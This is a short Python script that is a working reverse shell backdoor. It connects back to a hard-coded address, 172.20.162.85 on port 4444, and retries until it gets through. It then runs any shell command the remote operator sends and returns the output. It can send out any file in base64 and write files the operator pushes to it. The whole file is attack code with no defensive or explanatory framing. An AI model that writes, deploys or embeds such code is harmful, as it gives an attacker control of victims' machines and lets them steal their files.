import socket
import json
import subprocess
import os
import base64 
import time

def server(ip, port):
    global connection 
    connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    while True:
        try:
            connection.connect((ip, port))
            break
        except ConnectionRefusedError:
            time.sleep(5)

def send(data):
    json_data = json.dumps(data)
    connection.send(json_data.encode('utf-8'))

def recieve():
    json_data = '' 
    while True:
        try:
            json_data += connection.recv(1024).decode('utf-8')
            return json.loads(json_data)
        except ValueError:
            continue

def run():
    while True:
        command = recieve()
        if command == 'exit':
            break
        elif command[:2] == 'cd' and len(command) > 1:
            try:
                os.chdir(command[3:])
                send(f"[+] Changed directory to: {os.getcwd()}")
            except FileNotFoundError:
                send(f"[-] Directory not found: {command[3:]}")
            except Exception as e:
                send(f"[-] Error changing directory: {str(e)}")
        elif command [:8] == 'download':
            try:
                with open(command[9:], 'rb') as f:
                    send(base64.b64encode(f.read()).decode('utf-8'))
            except FileNotFoundError:
                send("")  # Send empty string if file not found
        elif command[:6] == 'upload':
            try:
                with open(command[7:], 'wb') as f:
                    file_data = recieve()
                    if file_data:  # Check if file data is not empty
                        f.write(base64.b64decode(file_data))
                        send(f"[+] File {command[7:]} uploaded successfully")
                    else:
                        send(f"[-] Failed to upload {command[7:]} - file not found on server")
            except Exception as e:
                send(f"[-] Error uploading file: {str(e)}")
        else:
            process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stdin=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
            result = process.stdout.read() + process.stderr.read()
            send(result)

server('172.20.162.85', 4444) 
run()